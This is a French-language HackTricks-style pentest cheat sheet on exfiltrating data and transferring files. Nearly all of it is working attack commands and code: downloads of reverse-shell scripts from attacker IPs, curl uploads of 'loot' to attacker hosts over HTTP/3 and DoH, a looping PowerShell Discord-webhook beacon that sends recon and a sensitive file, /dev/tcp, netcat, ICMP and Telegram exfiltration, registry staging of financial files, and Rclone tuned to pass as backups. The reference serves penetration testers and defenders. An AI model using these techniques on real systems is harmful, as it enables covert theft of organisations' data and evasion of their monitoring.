# Exfiltration

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Pour un exemple de bout en bout montrant comment préparer des données à exfiltrer dans `C:\Users\Public` et les exfiltrer avec Rclone en imitant des sauvegardes légitimes, consultez le processus ci-dessous.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Domaines couramment autorisés pour l’exfiltration d’informations

Consultez [https://lots-project.com/](https://lots-project.com/) pour trouver des domaines couramment autorisés susceptibles d’être détournés

## <span class="translation-source-anchor" id="copypaste-base64"></span>Copier\&Coller Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Téléverser des fichiers

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer affichant les requêtes GET et POST (ainsi que les en-têtes)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Module Python [uploadserver](https://pypi.org/project/uploadserver/) :

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Serveur HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Si les contrôles de sortie sont configurés pour inspecter le **TCP/443** classique, mais sont permissifs avec le **UDP/443**, forcer l’utilisation de **HTTP/3** peut faire passer le transfert par **QUIC** au lieu de TLS sur TCP. Le point de terminaison de l’attaquant doit prendre en charge HTTP/3 nativement (par exemple, un proxy inverse ou un point de terminaison de téléversement annonçant déjà `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Un article de recherche de 2025 (QUIC-Exfil) a révélé que les en-têtes chiffrés de QUIC et les changements dynamiques d’adresse peuvent rendre la détection de l’exfiltration au niveau du pare-feu plus difficile que pour les canaux fondés sur TLS ou DNS, et a présenté une méthode utilisant l’adresse préférée du serveur qui camoufle l’exfiltration en migration de connexion côté serveur.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Téléversements vers un stockage d’objets avec URL pré-signée ou délégation

Lorsque vous pouvez créer ou obtenir une **URL signée** de courte durée, la victime n’a besoin que d’un client HTTPS standard. Cela évite d’installer des kits de développement logiciel cloud ou des identifiants à longue durée de vie sur l’hôte.<sup>[[8]](#references)</sup> Cela peut également se fondre dans le trafic courant des services de stockage d’objets.

**Linux / macOS (requête `PUT` pré-signée AWS S3)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (requête `PUT` pré-signée AWS S3)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Les URL pré-signées / jetons SAS définissent généralement la portée du **chemin**, de la **méthode HTTP** et de la **date d’expiration**.<sup>[[8]](#references)[[10]](#references)</sup>
- Pour Azure Blob `Put Blob`, `x-ms-blob-type: BlockBlob` est obligatoire.<sup>[[10]](#references)</sup>
- Ce modèle fonctionne bien avec `curl`, `Invoke-WebRequest` ou tout implant personnalisé capable d’émettre une requête HTTPS `PUT` brute.

### goshs

[goshs](https://github.com/patrickhener/goshs) remplace `python3 -m http.server` sous la forme d’un binaire unique.<sup>[[4]](#references)</sup>
Il prend en charge le téléversement, le téléchargement, WebDAV, SFTP, SMB, TLS, l’authentification, les liens de partage et des fonctionnalités de collaboration OOB (DNS, SMTP, capture de hachages NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) pour le C2 et l’exfiltration de données

Les webhooks sont des points de terminaison HTTPS en écriture seule qui acceptent du JSON et éventuellement des fichiers. Ils sont couramment autorisés vers des domaines SaaS de confiance et ne nécessitent aucune clé OAuth/API, ce qui les rend utiles pour le beaconing et l’exfiltration à faible friction.<sup>[[5]](#references)[[6]](#references)</sup>

Idées clés :
- Point de terminaison : Discord utilise https://discord.com/api/webhooks/<id>/<token>
- Envoyer une requête POST multipart/form-data avec une partie nommée payload_json contenant {"content":"..."} et éventuellement des parties de fichier nommées file.
- Schéma de boucle opérateur : beacon périodique -> reconnaissance des répertoires -> exfiltration ciblée de fichiers -> dump de reconnaissance -> pause. Les réponses HTTP 204 NoContent/200 OK confirment la livraison.

PoC PowerShell (Discord) :

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Des modèles similaires s’appliquent à d’autres plateformes de collaboration (Slack/Teams) utilisant leurs webhooks entrants ; adaptez l’URL et le schéma JSON en conséquence.
- Pour l’analyse DFIR des artefacts du cache de Discord Desktop et la récupération de webhooks/API, consultez la page connexe ci-dessous.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Téléversement de fichiers via l’API Bot de Telegram

Les fichiers préparés peuvent être archivés et envoyés via HTTPS dans une conversation Telegram à l’aide de la méthode `sendDocument` de l’API Bot. Le cas cité a utilisé ce canal pour exfiltrer une archive.<sup>[[16]](#references)[[17]](#references)</sup>

L’expéditeur doit disposer d’un jeton de bot valide et d’une conversation de destination dans laquelle le bot peut publier. Indiquez la conversation dans `chat_id` et l’archive locale dans le champ `document` de type multipart/form-data. L’API hébergée limite actuellement les documents à 50 Mo ; vérifiez le champ JSON `ok` pour distinguer une réussite d’une erreur de l’API.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Artefacts du registre comme canal de retour

Lorsque du code s’exécute déjà dans un processus de build ou un worker de documentation et peut s’authentifier auprès d’un registre de paquets, le registre lui-même peut servir de canal de retour. Dans les exemples GemStuffer, une charge utile a créé un **nouveau gem** avec des fichiers de réponse récupérés et a tenté de le publier via RubyGems' `/api/v1/gems` ; une autre a écrit la réponse récupérée dans `README.md`, supprimé son chargeur `.yardopts`, et a tenté de publier une **nouvelle version du même gem**. Cela diffère d’un hook exécuté lors de l’installation et nécessite un identifiant de publication valide ainsi qu’un accès sortant au registre.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Une deuxième variante utilisait la **configuration des webhooks du registre comme espace de stockage**, et non comme rappel sortant. Elle compressait une réponse avec zlib, l’encodait en Base64 compatible avec les URL, supprimait le remplissage et la découpait en segments d’URL numérotés d’au plus 220 caractères. Avec une clé autorisée à gérer les webhooks, `POST /api/v1/web_hooks` accepte `gem_name` et `url` ; `GET /api/v1/web_hooks.json` répertorie les URL enregistrées pour ce compte. Des segments numérotés suivis d’un marqueur de fin permettent à un lecteur autorisé de reconstituer les données. L’hôte `example.com` de l’exemple n’était qu’un espace réservé dans la valeur enregistrée, et ne prouvait ni l’existence d’un point de terminaison C2 fonctionnel ni la réussite d’une livraison.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Pour le [chemin d’exécution initial de YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), le canal du registre n’est qu’une possibilité après l’exécution. Un `POST` réussi ou un artefact ultérieur lisible doit être observé séparément ; les exemples cités montrent principalement des tentatives de publication et d’enregistrement.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Valeurs du registre Windows pour le stockage temporaire et le retour des résultats

Avec une exécution de code sur un hôte Windows et l’autorisation d’écrire dans une clé HKLM, le contenu des fichiers peut être stocké temporairement dans des valeurs `REG_SZ` plutôt que dans des fichiers séparés. Dans le flux de travail décrit, PowerShell a sélectionné jusqu’à 40 fichiers selon leur extension et leur taille, les a encodés en Base64, puis a enregistré le chemin d’origine et le contenu encodé de chacun dans une valeur numérotée sous `HKLM:\SOFTWARE`. Le script a également écrit une valeur de décompte. Il s’agit d’un **stockage temporaire local**, et non d’une exfiltration effectuée par le registre lui-même ; le rapport décrit des copies SMB et un téléversement HTTP distincts.<sup>[[15]](#references)</sup>

Le même rapport décrit une tentative distincte de récupération d’identifiants de sauvegarde, exécutée via DCOM/CIM et utilisant le registre distant pour renvoyer les résultats de `HKLM\SOFTWARE\VC31`. Son issue était inconnue. L’exemple abrégé ci-dessous illustre le stockage temporaire de fichiers financiers, et non le chemin de retour antérieur.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Les noms des valeurs sont arbitraires. Dans ce schéma, le compteur est incrémenté **avant** la vérification de la taille encodée. Le script décrit supprimait également les erreurs d’écriture. Ainsi, `FINCOUNT` indique le nombre de fichiers pris en compte, pas nécessairement le nombre de valeurs écrites ; vérifiez quelles valeurs existent réellement.<sup>[[15]](#references)</sup> Pour un autre chemin de retour, voir [Récupération de la sortie WMI avec Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (exfiltration vers le stockage cloud ou objet)

Les opérateurs modernes **stockent souvent temporairement les données dérobées sur la machine** , puis utilisent [Rclone](https://rclone.org/) pour faire passer le transfert pour une tâche de sauvegarde ou de synchronisation ordinaire. Voici un schéma pratique :

1. Un service distant standard (`s3`, `webdav`, `drive`, `mega`, …)
2. Une surcouche `crypt` afin que **le contenu et les noms de fichiers soient chiffrés côté client**
3. Une surcouche `chunker` facultative si le fournisseur impose des limites de taille d’objet ou si vous souhaitez des unités de téléversement plus petites

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` peut chiffrer à la fois le contenu des fichiers et leurs noms.<sup>[[3]](#references)</sup>
- `chunker` divise de manière transparente les fichiers volumineux et les reconstitue lors du téléchargement.<sup>[[11]](#references)</sup>
- `rclone.conf` stocke les secrets de `crypt` sous une forme **obscurcie** , qui n’offre pas une protection forte des données au repos.<sup>[[3]](#references)</sup> Pour les opérations de courte durée, privilégiez un fichier de configuration temporaire dédié, puis supprimez-le. Si vous devez le conserver plus longtemps, privilégiez la gestion chiffrée de la configuration (`RCLONE_CONFIG_PASS` / `--password-command`) plutôt que de laisser un fichier `rclone.conf` non protégé sur le disque.<sup>[[11]](#references)</sup>
- Si la cible synchronise déjà **OneDrive**, **Google Drive** ou **Dropbox**, copier les données dérobées dans le répertoire synchronisé permet de profiter d’un client déjà approuvé, plutôt que d’installer un nouveau binaire de transfert.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Serveur FTP (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Serveur FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Serveur FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Client **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali en tant que serveur

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Ou créez un partage SMB **avec Samba** :

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) est une alternative sous forme de binaire unique qui partage des fichiers via SMB et récupère les hachages NTLM des clients qui se connectent.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

L’attaquant doit avoir SSHd en cours d’exécution.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Si la victime dispose de SSH, l’attaquant peut monter un répertoire de la victime sur sa propre machine.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Télécharger un fichier depuis la victime

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Téléverser un fichier vers la victime

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

merci à **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS sur HTTPS (DoH)

Si le DNS classique sur UDP/53 est bruyant ou bloqué, mais que le HTTPS sortant est largement autorisé, le schéma habituel d’exfiltration par étiquettes DNS peut être encapsulé dans des requêtes **DoH** adressées à un résolveur public. Veillez à ce que chaque étiquette soit bien en dessous de la limite DNS de 63 octets et utilisez un alphabet compatible avec DNS, comme Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Sur le serveur DNS faisant autorité pour `exf.attacker.tld`, triez les requêtes selon le préfixe numérique et reconstituez le flux Base32. Le transport reste ainsi dans HTTPS jusqu’au résolveur, plutôt que d’utiliser le DNS classique sur UDP/53.<sup>[[2]](#references)</sup>

Pour les outils de tunnel DNS bidirectionnel complets (`iodine`, `dnscat2`, etc.), consultez [la page sur le tunneling](tunneling-and-port-forwarding.md).

## **SMTP**

Si vous pouvez envoyer des données à un serveur SMTP, vous pouvez créer un serveur SMTP pour les recevoir avec Python :

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) peut lancer rapidement un serveur SMTP pour intercepter les rappels par e-mail lors de scénarios d’exfiltration OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Les e-mails et les rappels reçus s’affichent directement dans la sortie du terminal.
Peut être combiné au serveur de rappel DNS pour une couverture OOB complète :

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Par défaut sous XP et 2003 (sur les autres systèmes, il faut l’ajouter explicitement lors de l’installation)

Sous Kali, **démarrez le serveur TFTP** :

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Serveur TFTP en Python :**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Sur la **machine victime**, connectez-vous au serveur Kali :

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Téléchargez un fichier avec une ligne de code PHP :

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Victime**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Le programme `debug.exe` permet non seulement d’inspecter les binaires, mais aussi de les **reconstruire à partir de code hexadécimal**. Cela signifie qu’en fournissant le code hexadécimal d’un binaire, `debug.exe` peut générer le fichier binaire. Cependant, il est important de noter que debug.exe a une **limite : il ne peut assembler que des fichiers d’une taille maximale de 64 ko**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Copiez-collez ensuite le texte dans le shell Windows ; un fichier nommé nc.exe sera créé.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Transférer des fichiers vers Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [DNS public de Google - DNS sur HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` de Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord comme C2 et les traces mises en cache laissées derrière](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Webhooks Discord – Exécuter un webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Suite forensique Discord (analyseur de cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Importer des objets avec des URL pré-signées - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil : exploiter la fonctionnalité Server Preferred Address de QUIC pour mener des attaques d’exfiltration de données](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (API REST) - Stockage Azure](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Documentation de Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – enquête sur RubyGems et RubyDoc](https://www.rubyhack.ai/)
- [13] [Recherche en sécurité de JFrog – analyse de GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API de RubyGems.org – méthodes pour les gems et les webhooks](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM s’attaque aux écoles européennes](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag : des orcs à la frontière (livre blanc)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [ESET Research - Gorbag : des orcs à la frontière, collectant des renseignements depuis l’Ukraine](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [API Bot Telegram - sendDocument](https://core.telegram.org/bots/api#senddocument)
